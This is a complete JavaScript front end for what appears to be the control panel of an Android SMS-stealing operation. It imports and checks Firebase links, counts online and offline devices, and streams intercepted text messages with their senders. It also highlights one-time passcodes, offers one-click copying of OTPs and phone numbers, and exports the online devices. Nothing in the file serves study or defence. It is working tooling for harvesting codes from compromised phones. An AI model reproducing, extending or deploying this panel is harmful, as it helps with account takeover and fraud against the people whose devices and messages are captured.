(() => {
  const $ = (id) => document.getElementById(id);
  let STATE = { devices: [], messages: [], fb_status: [] };
  let FILTER = 'online';
  let TAB = 'devices';
  let sheetCtx = null;
  let sheetTimer = null;
  let lastReport = '';

  function toast(m) {
    const t = $('toast');
    if (!t) return;
    t.textContent = m;
    t.classList.add('show');
    setTimeout(() => t.classList.remove('show'), 1600);
  }
  function esc(s) {
    const d = document.createElement('div');
    d.textContent = s == null ? '' : String(s);
    return d.innerHTML;
  }
  function copyText(t) {
    navigator.clipboard.writeText(String(t || '')).then(() => toast('Copied'));
  }
  async function api(path, body) {
    const opt = body === undefined ? {} : {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body),
    };
    const r = await fetch(path, opt);
    if (r.status === 401) { location.replace('/login'); throw new Error('auth'); }
    const d = await r.json().catch(() => ({}));
    if (!r.ok || d.ok === false) throw new Error(d.error || r.statusText);
    return d;
  }

  function metrics() {
    const m = $('metrics');
    const tiles = [
      ['Live panels', STATE.live_panels || 0, 'live'],
      ['Online devices', STATE.online_count || 0, 'online'],
      ['Offline / dead', STATE.offline_count || 0, 'offline'],
      ['Total devices', STATE.total || 0, ''],
    ];
    m.innerHTML = tiles.map(([l, n, c]) =>
      `<div class="tile"><span class="muted">${l}</span><div class="number ${c}">${n}</div></div>`
    ).join('');
  }

  function renderDevices() {
    let list = STATE.devices || [];
    if (FILTER === 'online') list = list.filter(d => d.online);
    if (FILTER === 'offline') list = list.filter(d => !d.online);
    const q = ($('search').value || '').trim().toLowerCase();
    if (q) {
      list = list.filter(d =>
        JSON.stringify(d).toLowerCase().includes(q)
      );
    }
    const box = $('list');
    if (!list.length) {
      box.innerHTML = '<div class="empty">No devices in this filter.</div>';
      return;
    }
    box.innerHTML =
      `<div class="row labels"><span>Number</span><span>Android ID / Firebase</span><span>Status</span><span>SMS</span><span></span></div>` +
      list.map(d => {
        const nums = (d.numbers && d.numbers.length) ? d.numbers.join(' · ') : 'No number in payload';
        const st = d.online ? '<span class="tag online">ONLINE</span>' : '<span class="tag offline">OFFLINE</span>';
        return `<button type="button" class="row" data-id="${esc(d.id)}" data-fb="${esc(d.fb)}" data-num="${esc((d.numbers||[])[0]||d.id)}">
          <span class="num-cell">${esc(nums)}</span>
          <span><span class="mono">${esc(d.android_id||d.id)}</span><br><span class="muted">${esc(d.fb||'')}</span></span>
          <span>${st}</span>
          <span class="muted">${d.msg_count||0}</span>
          <span>›</span>
        </button>`;
      }).join('');
    box.querySelectorAll('.row[data-id]').forEach(btn => {
      btn.onclick = () => {
        const num = btn.dataset.num;
        if (/\d{10}/.test(num)) copyText(num);
        openDevice(btn.dataset.id, btn.dataset.fb, num);
      };
    });
  }

  function renderLive() {
    const msgs = STATE.messages || [];
    $('msg-meta').textContent = msgs.length + ' recent';
    const box = $('live-list');
    if (!msgs.length) {
      box.innerHTML = '<div class="empty">No live messages yet. Import live Firebase links.</div>';
      return;
    }
    box.innerHTML = msgs.map(m => {
      let body = esc(m.body || '');
      if (m.otp) body = body.replace(esc(m.otp), `<span class="otp">${esc(m.otp)}</span>`);
      return `<article>
        <div class="meta">
          <b class="copy-num" data-n="${esc(m.number)}">${esc(m.number)}</b>
          · ${esc(m.sender)} · ${esc(m.time||'')} · <span class="mono">${esc((m.device_id||'').slice(0,12))}</span>
        </div>
        <div>${body}</div>
        ${m.otp ? `<button type="button" class="chip" data-otp="${esc(m.otp)}">Copy ${esc(m.otp)}</button>` : ''}
      </article>`;
    }).join('');
    box.querySelectorAll('.copy-num').forEach(el => el.onclick = () => copyText(el.dataset.n));
    box.querySelectorAll('[data-otp]').forEach(el => el.onclick = () => copyText(el.dataset.otp));
  }

  function renderFb() {
    const list = STATE.fb_status || [];
    const box = $('fb-list');
    if (!list.length) {
      box.innerHTML = '<div class="empty">No Firebase sources. Import links.</div>';
      return;
    }
    box.innerHTML = list.map(s => {
      const tag = s.ok ? '<span class="tag live">LIVE</span>' : `<span class="tag offline">${esc(s.error||'DEAD')}</span>`;
      return `<div class="row projects">
        <span class="mono">${esc(s.url)}</span>
        <span>${tag}</span>
        <span class="muted">${s.devices||0} devices · ${s.online||0} online</span>
        <span class="muted">${s.ms||0}ms</span>
        <button type="button" class="mini danger" data-rm="${esc(s.url)}">Remove</button>
      </div>`;
    }).join('');
    box.querySelectorAll('[data-rm]').forEach(b => b.onclick = async () => {
      await api('/api/firebases', undefined).catch(()=>{});
      await fetch('/api/firebases', { method:'DELETE', headers:{'Content-Type':'application/json'}, body: JSON.stringify({url:b.dataset.rm})});
      toast('Removed'); pull();
    });
  }

  function render() {
    metrics();
    const scan = STATE.last_scan_s != null ? ` · scan ${STATE.last_scan_s}s` : '';
    $('sync').textContent = `Synced · ${STATE.live_panels||0} live panels · ${STATE.online_count||0} online${scan}`;
    $('sync').className = STATE.live_panels ? 'ok' : 'bad';
    renderDevices();
    renderLive();
    renderFb();
  }

  async function pull() {
    try {
      const d = await api('/api/state');
      STATE = d;
      render();
    } catch (e) {
      $('sync').textContent = e.message;
      $('sync').className = 'bad';
    }
  }

  async function openDevice(id, fb, title) {
    sheetCtx = { id, fb, title };
    $('name').textContent = title || id;
    $('source').textContent = 'Android ID: ' + id + ' · ' + fb;
    $('history').innerHTML = '<div class="empty">Loading…</div>';
    $('detail').showModal();
    await loadSheet();
    if (sheetTimer) clearInterval(sheetTimer);
    sheetTimer = setInterval(loadSheet, 5000);
  }

  async function loadSheet() {
    if (!sheetCtx) return;
    const { id, fb } = sheetCtx;
    try {
      const r = await fetch('/api/device/' + encodeURIComponent(id) + '/messages?fb=' + encodeURIComponent(fb));
      const d = await r.json();
      if (!d.ok) { $('history').innerHTML = `<div class="empty">${esc(d.error)}</div>`; return; }
      if (d.numbers && d.numbers.length) {
        $('name').textContent = d.numbers[0];
        $('source').textContent = 'Numbers: ' + d.numbers.join(', ') + ' · Android ID: ' + id;
      }
      if (!d.messages.length) {
        $('history').innerHTML = '<div class="empty">No messages</div>';
        return;
      }
      $('history').innerHTML = d.messages.map(m => {
        let body = esc(m.body || '');
        if (m.otp) body = body.replace(esc(m.otp), `<span class="otp">${esc(m.otp)}</span>`);
        return `<article><span class="muted">${esc(m.sender)} · ${esc(m.time||'')}</span><div>${body}</div>
          ${m.otp?`<button type="button" class="chip" data-otp="${esc(m.otp)}">Copy OTP</button>`:''}</article>`;
      }).join('');
      $('history').querySelectorAll('[data-otp]').forEach(el => el.onclick = () => copyText(el.dataset.otp));
    } catch (e) {
      $('history').innerHTML = `<div class="empty">${esc(String(e))}</div>`;
    }
  }

  $('detail').addEventListener('close', () => {
    if (sheetTimer) clearInterval(sheetTimer);
    sheetTimer = null;
    sheetCtx = null;
  });
  $('name').onclick = () => copyText($('name').textContent);

  document.querySelectorAll('nav [data-tab]').forEach(btn => {
    btn.onclick = () => {
      TAB = btn.dataset.tab;
      document.querySelectorAll('nav [data-tab]').forEach(b => b.classList.toggle('active', b === btn));
      document.querySelectorAll('.panel').forEach(p => { p.hidden = true; });
      const map = { devices: 'panel-devices', messages: 'panel-messages', checker: 'panel-checker', projects: 'panel-projects' };
      $(map[TAB]).hidden = false;
      $('title').textContent = ({ devices:'Device overview', messages:'Live SMS', checker:'Live checker', projects:'Firebase sources' })[TAB];
    };
  });

  document.querySelectorAll('.subtabs [data-filter]').forEach(btn => {
    btn.onclick = () => {
      FILTER = btn.dataset.filter;
      document.querySelectorAll('.subtabs [data-filter]').forEach(b => b.classList.toggle('active', b === btn));
      renderDevices();
    };
  });

  $('search').oninput = () => renderDevices();
  $('refresh').onclick = async () => {
    $('sync').textContent = 'Refreshing…';
    await api('/api/refresh', {});
    await pull();
    toast('Refreshed');
  };
  $('export').onclick = () => { location.href = '/api/export/online?format=txt'; };
  $('logout').onclick = () => { location.href = '/logout'; };

  $('import').onclick = () => { $('bulk').showModal(); $('result').textContent = ''; };
  $('submit').onclick = async () => {
    const links = $('urls').value;
    try {
      const d = await api('/api/firebases', { links });
      $('result').textContent = `Imported ${d.count} · total ${d.total}`;
      toast('Imported');
      setTimeout(pull, 600);
    } catch (e) {
      $('result').textContent = e.message;
    }
  };

  $('run-check').onclick = async () => {
    $('check-report').textContent = 'Scanning…';
    try {
      const d = await api('/api/check', { links: $('check-urls').value });
      lastReport = d.report || '';
      $('check-report').textContent = lastReport;
      toast(`Live ${d.live} · Dead ${d.dead}`);
    } catch (e) {
      $('check-report').textContent = e.message;
    }
  };
  $('copy-report').onclick = () => {
    if (!lastReport) return toast('Run checker first');
    copyText(lastReport);
  };
  $('import-live').onclick = async () => {
    if (!lastReport) return toast('Run checker first');
    try {
      const d = await api('/api/check', { links: $('check-urls').value });
      if (!(d.live_urls || []).length) return toast('No live urls');
      await api('/api/firebases', { urls: d.live_urls });
      toast('Imported ' + d.live_urls.length + ' live');
      setTimeout(pull, 600);
    } catch (e) { toast(e.message); }
  };
  $('prune').onclick = async () => {
    if (!confirm('Remove all dead Firebase sources?')) return;
    const r = await fetch('/api/firebases', {
      method: 'DELETE',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ prune_dead: true }),
    });
    const d = await r.json();
    toast('Removed ' + (d.removed || 0));
    pull();
  };

  pull();
  setInterval(() => { if (!document.hidden) pull(); }, 8000);
})();
